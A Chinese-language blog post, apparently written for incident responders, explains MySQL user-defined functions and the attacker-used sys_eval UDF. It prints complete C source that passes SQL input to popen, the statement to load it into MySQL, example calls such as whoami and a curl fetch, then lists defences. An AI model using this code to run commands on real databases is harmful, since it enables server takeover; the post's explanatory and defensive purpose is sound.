---
title: "UDF"
date: 2026-10-28 16:06:26
categories:
  - 网络安全
  - 应急响应
  - 知识补充
tags:
  - 应急响应
---

<!-- more -->

用户自定义函数（UDF，User Defined Function）是指在数据库中由用户自定义并加载的函数，他们可以扩展数据库的功能，通常用于实现数据库管理系统（DBMS）本身不支持的特定功能。Mysql和其他数据库（如PostgreSQL、SQLite）都支持UDF，他们可以用来处理更复杂的任务，提供原生SQL无法完成的功能。

1. 用户自定义函数（UDF）概述：

- 功能：UDF允许用户编写自己的函数，并将其集成到数据库系统中。这些函数可以在SQL查询中像内建函数一样被调用。

- 使用场景：通常用于云计算、字符串处理、加密、解密、数学运算、日志记录等功能。

- 开发功能：UDF是通过数据库引擎加载共享库（通常是.so文件，或在Windows上是.dll文件）来实现的。用户需要编写C或者C++代码来实现这些函数，然后他们编译为动态链接库并加载到数据库中。

1. sys_eval实例与远程命令执行：

就比如sys_eval是一个自定义的UDF，它通过一个共享库mysqludf.so来加载，并允许执行系统命令。这个函数的本质是：

- **让数据库执行任何传递给它的命令字符串，通常这是通过调用系统的shell来执行命令。**

- 通过SQL查询直接调用该函数，例如：

```sql
select sys_eval('whoami');
select sys_eval('curl http://example.com');
```

功能说明：

- sys_eval的作用是允许执行操作系统级别的命令，从而可以访问和控制操作系统的资源。例如，它可以让攻击者获取当前用户信息（如whoami）、执行文件下载（如wget）、执行远程命令等。

- **共享库 mysqludf.so 是 UDF 的实现，它通常由攻击者编写并上传到数据库系统，目的是利用数据库的 UDF 功能来执行任意的 shell 命令。**

1. 如何创建一个UDF（用户定义函数）：

在Mysql中，创建UDF通常需要一下几个步骤

1. 编写C/C++代码：首先，编写 UDF 函数的 C/C++ 代码，通常是系统命令的包装函数。例子：

```c
#include <mysql/mysql.h>
#include <stdio.h>
#include <stdlib.h>

my_bool sys_eval_init(UDF_INIT *initid, UDF_ARGS *args, char *message);
void sys_eval_deinit(UDF_INIT *initid);
char *sys_eval(UDF_INIT *initid, UDF_ARGS *args, char *result, unsigned long *length, char *is_null, char *error);

my_bool sys_eval_init(UDF_INIT *initid, UDF_ARGS *args, char *message) {
    if (args->arg_count != 1) {
        strcpy(message, "One argument required");
        return 1;
    }
    return 0;
}

void sys_eval_deinit(UDF_INIT *initid) {}

char *sys_eval(UDF_INIT *initid, UDF_ARGS *args, char *result, unsigned long *length, char *is_null, char *error) {
    char command[255];
    snprintf(command, sizeof(command), "%s", args->args[0]);
    FILE *fp = popen(command, "r");
    if (fp == NULL) {
        strcpy(error, "Command failed");
        return NULL;
    }
    fread(result, sizeof(char), 255, fp);
    *length = strlen(result);
    fclose(fp);
    return result;
}

```

1. 编译并创建共享库：将该代码编译成一个共享库文件（例如 mysqludf.so）。

1. 加载 UDF 到 MySQL：将编写好的共享库加载到 MySQL 中，并创建相应的函数：

```c
CREATE FUNCTION sys_eval RETURNS STRING SONAME 'mysqludf.so';
```

1. 调用 UDF 函数：一旦 UDF 被加载，可以在 SQL 查询中像调用其他 MySQL 函数一样调用它：

```sql
SELECT sys_eval('whoami');
```

## 4. 风险和防护：

由于 UDF 可以让数据库执行操作系统级别的命令，因此它是攻击者入侵系统的一个常见途径。例如，攻击者可以利用 SQL 注入漏洞来执行 UDF，进而执行任意的系统命令，导致严重的安全风险。

防护措施：

禁用 UDF 功能：如果不需要自定义函数的功能，可以禁用它，避免潜在的安全风险。

使用严格的权限管理：只允许可信的用户能够加载 UDF，限制 root 或高权限用户的访问。

检测异常行为：监控数据库的异常查询和操作，及时发现潜在的恶意活动。

限制系统命令的执行：确保数据库和操作系统的配置不会允许执行潜在的恶意命令。

总结来说，sys_eval 这样的 UDF 本质上是一个可以执行任意操作系统命令的工具，通常被攻击者用来获得对系统的控制，采取必要的安全防护措施至关重要。如果您在自己的系统中发现类似的 UDF，请尽快移除并修复潜在的漏洞。